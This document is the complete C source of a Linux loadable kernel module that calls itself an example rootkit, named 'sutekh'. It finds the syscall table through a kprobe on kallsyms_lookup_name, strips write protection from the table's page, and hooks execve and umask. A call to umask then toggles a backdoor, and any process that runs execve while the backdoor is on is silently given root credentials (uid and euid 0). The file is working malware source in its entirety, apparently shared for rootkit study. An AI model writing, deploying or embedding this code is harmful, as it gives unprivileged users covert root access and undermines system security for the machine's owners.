/* An example rootkit that gives root permissions to a userland process */

#include <asm/unistd.h>
#include <asm/cacheflush.h>
#include <asm/pgtable_types.h>
#include <linux/init.h>
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/syscalls.h>
#include <linux/fs.h>
#include <linux/sched.h>
#include <linux/cred.h>
#include <linux/sched.h>
#include <linux/module.h>
#include <linux/syscalls.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/version.h> 
#include <linux/mm.h>
#include <linux/gfp.h>
#include <linux/slab.h>
#include <linux/device.h>
#include <linux/pci.h>
#include <linux/cdev.h>
#include <linux/mm.h>
#include <linux/wait.h>
#include <linux/poll.h>
#include <linux/delay.h>
#include <linux/signal.h>
#include <linux/sched/task.h>
#include <linux/dma-map-ops.h>
#include <linux/rculist.h>
#include <linux/proc_ns.h>
#include <linux/fdtable.h>

#define MA "@Pink_P4nther"
#define MD "Example Rootkit"
#define ML "GPL"
#define MV "1.1"


#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,7,0)
#define KPROBE_LOOKUP 1
#include <linux/kprobes.h>
static struct kprobe kp = {
	    .symbol_name = "kallsyms_lookup_name"
};
#endif

/* Enable root escalation flag */
int ref = 0;

/* Syscall table address */
void **sct_address;

/* Set sys_call_table address to sct_address */
void set_sct_addr(void);

/* Execve syscall hook */
asmlinkage int (*origin_execvecall) (const char *filename, const char *const argv[], const char *const envp[]);

/* Mal execve hook syscall */
asmlinkage int mal_execve(const char *filename, const char *const argv[], const char *const envp[])
{
	if (ref == 1){
		printk(KERN_INFO "[+] Giving r00t!");
		
		/* Create process cred struct */
		struct cred *np;
		/* Create uid struct */
		kuid_t nuid;
		/* Set uid struct value to 0 */
		nuid.val = 0;
		
		/* Prepares new set of credentials for task_struct of current process */
		np = prepare_creds();
		/* Set uid of new cred struct to 0 */
		np->uid = nuid;
		/* Set euid of new cred struct to 0 */
		np->euid = nuid;
		/* Commit cred to task_struct of process */
		commit_creds(np);
	}
	/* Call original execve syscall */
	return origin_execvecall(filename,argv,envp);
}

/* Umask syscall hook */
asmlinkage int (*origin_umaskcall) (mode_t mask);

/* Mal umask hook syscall */
asmlinkage int mal_umask(mode_t mask){
	if (ref == 0){
		/* Set enable root escalation flag */
		ref = 1;
	} else{
		/* Unset enable root escalation flag */
		ref = 0;
	}
	/* Call original umask syscall */
	return origin_umaskcall(mask);
}

void
set_sct_addr(void)
{
	pr_info("sutekh: Setting SCT address\n");
	unsigned long *syscall_table;
	
#ifdef KPROBE_LOOKUP
	pr_info("sutekh: Using kprobe to find SCT\n");
	typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
	pr_info("sutekh: Defining kprobe\n");
	kallsyms_lookup_name_t kallsyms_lookup_name;
	pr_info("sutekh: Declaring kprobe\n");
	register_kprobe(&kp);
	pr_info("sutekh: Registering kprobe\n");
	kallsyms_lookup_name = (kallsyms_lookup_name_t) kp.addr;
	pr_info("sutekh: kprobe registered\n");
	unregister_kprobe(&kp);
	printk(KERN_CRIT "sutekh: kallsyms_lookup_name found at %p\n", kallsyms_lookup_name);

	syscall_table = (unsigned long*)kallsyms_lookup_name("sys_call_table");
	printk(KERN_CRIT "sutekh: sys_call_table found at %p\n", syscall_table);
	sct_address = (void*)syscall_table;
	#endif

}




/* Make SCT writeable */
int sct_w(unsigned long sct_addr)
{
	unsigned int level;
	pte_t *pte = lookup_address(sct_addr,&level);
	if (pte->pte &~_PAGE_RW)
	{
		pte->pte |=_PAGE_RW;
	}
	return 0;
}

/* Make SCT write protected */
int sct_xw(unsigned long sct_addr)
{
	unsigned int level;
	pte_t *pte = lookup_address(sct_addr, &level);
	pte->pte = pte->pte &~_PAGE_RW;
	return 0;
}

/* Loads LKM */
static int __init hload(void)
{
	/* Set syscall table address */
	set_sct_addr();
	/* Set pointer to original syscalls */
	origin_execvecall = sct_address[__NR_execve];
	origin_umaskcall = sct_address[__NR_umask];
	/* Make SCT writeable */
	sct_w((unsigned long)sct_address);

	/* Hook execve and umask syscalls */
	sct_address[__NR_execve] = mal_execve;
	sct_address[__NR_umask] = mal_umask;
	/* Set SCT write protected */
	sct_xw((unsigned long)sct_address);

	printk(KERN_INFO "[?] SCT: [0x%llx]\n[?] EXECVE: [0x%llx]\n[?] UMASK: [0x%llx]",sct_address,sct_address[__NR_execve],sct_address[__NR_umask]);

	return 0;
}

/* Unloads LKM */
static void __exit hunload(void)
{
	/* Rewrite the original syscall addresses back into the SCT page */
	sct_w((unsigned long )sct_address);
	sct_address[__NR_execve] = origin_execvecall;
	sct_address[__NR_umask] = origin_umaskcall;

	/* Make SCT page write protected */
	sct_xw((unsigned long)sct_address);
}

module_init(hload);
module_exit(hunload);

MODULE_LICENSE(ML);
MODULE_AUTHOR(MA);
MODULE_DESCRIPTION(MD);
MODULE_VERSION(MV);
